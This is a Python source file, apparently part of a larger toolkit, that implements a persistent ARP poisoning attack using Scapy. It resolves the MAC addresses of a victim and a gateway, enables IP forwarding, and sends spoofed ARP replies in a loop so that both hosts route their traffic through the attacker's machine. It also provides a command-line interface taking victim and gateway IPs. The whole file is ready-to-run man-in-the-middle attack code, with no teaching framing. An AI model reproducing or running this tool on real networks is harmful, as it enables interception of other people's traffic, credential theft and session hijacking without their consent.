"""Automated, persistent ARP poisoning."""

from __future__ import annotations

import argparse
import logging
import sys
import threading
import time
from typing import Optional

from scapy.all import ARP, Ether, conf, sendp

from .utils.net import (
    get_mac,
    get_own_mac,
    enable_ip_forwarding,
    restore_ip_forwarding,
    require_root,
)

log = logging.getLogger("arp_poison")

class ArpPoisoner:
    """Persistently ARP-poison a victim.
    
    Tells the victim that the gateway IP is at our MAC,
    and tells the gateway that the victim IP is at our MAC,
    so both send their traffic to us. IP forwarding keeps the
    connection alive.
    """

    def __init__(
        self,
        victim_ip: str,
        gateway_ip: str,
        iface: Optional[str] = None,
        interval: float = 2.0,
    ) -> None:
        self.victim_ip = victim_ip
        self.gateway_ip = gateway_ip
        self.iface = iface or conf.iface
        self.interval = interval

        self.my_mac: Optional[str] = None
        self.victim_mac: Optional[str] = None
        self.gateway_mac: Optional[str] = None

        self._prev_forward: Optional[str] = None
        self._stop = threading.Event()
        self._thread: Optional[threading.Thread] = None

    # lifecycle

    def start(self) -> None:
        require_root()
        self._resolve()
        self._prev_forward = enable_ip_forwarding()
        self._stop.clear()
        self._thread = threading.Thread(target=self._loop, daemon=True)
        self._thread.start()
        log.info("poisoning victim=%s gateway=%s every=%.1fs",
                 self.victim_ip, self.gateway_ip, self.interval)

    def stop(self) -> None:
        self._stop.set()
        if self._thread:
            self._thread.join()
        self._restore_targets()
        restore_ip_forwarding(self._prev_forward)
        log.info("ARP poisoner stopped, caches restored.")

    # internals
    def _resolve(self) -> None:
        self.my_mac = get_own_mac(self.iface)
        self.victim_mac = get_mac(self.victim_ip, self.iface)
        self.gateway_mac = get_mac(self.gateway_ip, self.iface)

        if self.victim_mac is None:
            sys.exit(f"[arp_poison] could not resolve victim MAC ({self.victim_ip})")

        if self.gateway_mac is None:
            sys.exit(f"[arp_poison] could not resolve gateway MAC ({self.gateway_ip})")

        log.info("me=%s victim=%s gateway=%s",
                 self.my_mac, self.victim_mac, self.gateway_mac)

    def _poison_packet(self, target_ip, target_mac, spoofed_ip) -> Ether:
        # op=2 is an ARP reply: "spoofed_ip is at my_mac" sent to target.
        return Ether(dst=target_mac) / ARP(
            op=2,
            psrc=spoofed_ip,
            hwsrc=self.my_mac,
            pdst=target_ip,
            hwdst=target_mac,
        )

    def _loop(self) -> None:
        while not self._stop.is_set():
            # victim: "gateway is at my MAC"
            sendp(self._poison_packet(self.victim_ip, self.victim_mac, self.gateway_ip),
                  iface=self.iface, verbose=False)
            # gateway: "victim is at my MAC"
            sendp(self._poison_packet(self.gateway_ip, self.gateway_mac, self.victim_ip),
                  iface=self.iface, verbose=False)
            self._stop.wait(self.interval)

    def _restore_targets(self) -> None:
        if not (self.victim_mac and self.gateway_mac):
            return
        # Re-bind the true MACs; send a few so the correction isn't missed.
        victim_fix = Ether(dst=self.victim_mac) / ARP(
            op=2, psrc=self.gateway_ip, hwsrc=self.gateway_mac,
            pdst=self.victim_ip, hwdst=self.victim_mac,
        )
        gateway_fix = Ether(dst=self.gateway_mac) / ARP(
            op=2, psrc=self.victim_ip, hwsrc=self.victim_mac,
            pdst=self.gateway_ip, hwdst=self.gateway_mac,
        )
        for _ in range(5):
            sendp(victim_fix, iface=self.iface, verbose=False)
            sendp(gateway_fix, iface=self.iface, verbose=False)

def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="arp_poison",
        description="Persistently ARP-poison a victim/gateway pair.",
    )

    parser.add_argument("--victim", required=True, help="victim IP")
    parser.add_argument("--gateway", required=True, help="gateway IP")
    parser.add_argument("-i", "--iface", help="interface (default: Scapy's)")
    parser.add_argument("--interval", type=float, default=2.0, help="seconds between re-poison bursts")
    parser.add_argument("-v", "--verbose", action="store_true")

    return parser

def main(argv: Optional[list[str]] = None) -> None:
    args = build_parser().parse_args(argv)
    logging.basicConfig(
        level=logging.DEBUG if args.verbose else logging.INFO,
        format="%(asctime)s [%(name)s] %(message)s",
        datefmt="%H:%M:%S",
    )
    poisoner = ArpPoisoner(
        victim_ip=args.victim,
        gateway_ip=args.gateway,
        iface=args.iface,
        interval=args.interval,
    )
    poisoner.start()
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        pass
    finally:
        poisoner.stop()


if __name__ == "__main__":
    main()
